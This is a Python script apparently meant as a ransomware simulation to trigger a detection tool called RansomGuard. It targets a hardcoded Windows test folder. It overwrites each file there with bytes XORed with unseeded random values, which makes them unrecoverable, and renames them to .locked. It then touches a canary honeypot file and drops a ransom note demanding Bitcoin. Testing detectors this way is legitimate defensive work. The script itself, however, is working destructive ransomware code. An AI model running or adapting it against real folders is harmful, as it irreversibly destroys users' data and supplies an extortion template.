#!/usr/bin/env python3
r"""
RansomGuard Demo - Ransomware Attack Script
Targets: C:\Users\yuhon\OneDrive\Desktop\Ransomeware_test_folder
"""

import os, sys, time, random, struct, math

# ── EDIT THIS to point at your test folder ──────────────────────────
TARGET_FOLDER = r"C:\Users\yuhon\OneDrive\Desktop\Ransomeware_test_folder"
CANARY_NAME   = ".canary_q4_financial_backup.xlsx"
# ────────────────────────────────────────────────────────────────────

RANSOM_NOTE = """
!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!
        YOUR FILES HAVE BEEN ENCRYPTED
!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!

All your important documents have been encrypted.

TO RECOVER:
  Send 0.5 BTC to wallet: 1A1zP1eP5QGefi2DMPTfTL5SLmv7Divf

Files deleted in 72 hours.
"""

def shannon_entropy(data):
    if not data: return 0.0
    freq = [0]*256
    for b in data: freq[b] += 1
    n = len(data); e = 0.0
    for f in freq:
        if f:
            p = f/n; e -= p*math.log2(p)
    return round(e, 4)

def encrypt(data, key):
    kb = struct.pack(">Q", key)
    out = bytearray()
    for i, b in enumerate(data):
        out.append((b ^ kb[i%8] ^ random.randint(0,255)) & 0xFF)
    out.extend(random.randbytes(64))
    return bytes(out)

def log(msg, col="\033[97m"):
    print(f"{col}[{time.strftime('%H:%M:%S')}] {msg}\033[0m")

def attack():
    if not os.path.isdir(TARGET_FOLDER):
        log(f"ERROR: Folder not found: {TARGET_FOLDER}", "\033[91m")
        log("Run the PowerShell command to create test files first!", "\033[93m")
        sys.exit(1)

    # Get all real files (skip .locked, ransom note, vault backup)
    files = [
        f for f in os.listdir(TARGET_FOLDER)
        if os.path.isfile(os.path.join(TARGET_FOLDER, f))
        and not f.endswith('.locked')
        and f != 'HOW_TO_DECRYPT.txt'
        and not f.startswith('.vault')
        and f != CANARY_NAME   # we'll touch canary separately at the end
    ]

    if not files:
        log("ERROR: No files to encrypt! Folder is empty or only has the canary.", "\033[91m")
        log("Run the PowerShell command to create test files first!", "\033[93m")
        sys.exit(1)

    log(f"Starting ransomware attack on {len(files)} files...", "\033[96m")
    key = random.randint(1, 0xFFFFFFFFFFFFFFFF)
    log(f"Encryption key: 0x{key:016X}", "\033[96m")
    time.sleep(2)

    # ── STEP 1: Encrypt + rename every file to filename.ext.locked ──
    for fn in files:
        src = os.path.join(TARGET_FOLDER, fn)
        with open(src, 'rb') as f: orig = f.read()
        orig_ent = shannon_entropy(orig)

        enc = encrypt(orig, key)
        enc_ent = shannon_entropy(enc)

        # Overwrite with encrypted bytes
        with open(src, 'wb') as f: f.write(enc)

        # Rename: Report_Q4.docx → Report_Q4.docx.locked
        locked = src + '.locked'
        os.rename(src, locked)

        log(f"LOCKED: {fn} → {fn}.locked  [entropy {orig_ent:.2f}→{enc_ent:.2f}]", "\033[92m")
        time.sleep(0.3)

    # ── STEP 2: Touch the canary file (trips the tripwire) ──────────
    canary_path = os.path.join(TARGET_FOLDER, CANARY_NAME)
    if os.path.exists(canary_path):
        log("Touching canary honeypot file...", "\033[93m")
        with open(canary_path, 'ab') as f:
            f.write(b'\x00RANSOMWARE_MARKER\x00')
        time.sleep(0.2)

    # ── STEP 3: Drop ransom note ──────────────────────────────────
    note = os.path.join(TARGET_FOLDER, "HOW_TO_DECRYPT.txt")
    with open(note, 'w') as f: f.write(RANSOM_NOTE)
    log("Dropped ransom note: HOW_TO_DECRYPT.txt", "\033[93m")
    log("Attack complete! Watch the RansomGuard UI for the RED ALERT!", "\033[97m")

if __name__ == "__main__":
    attack()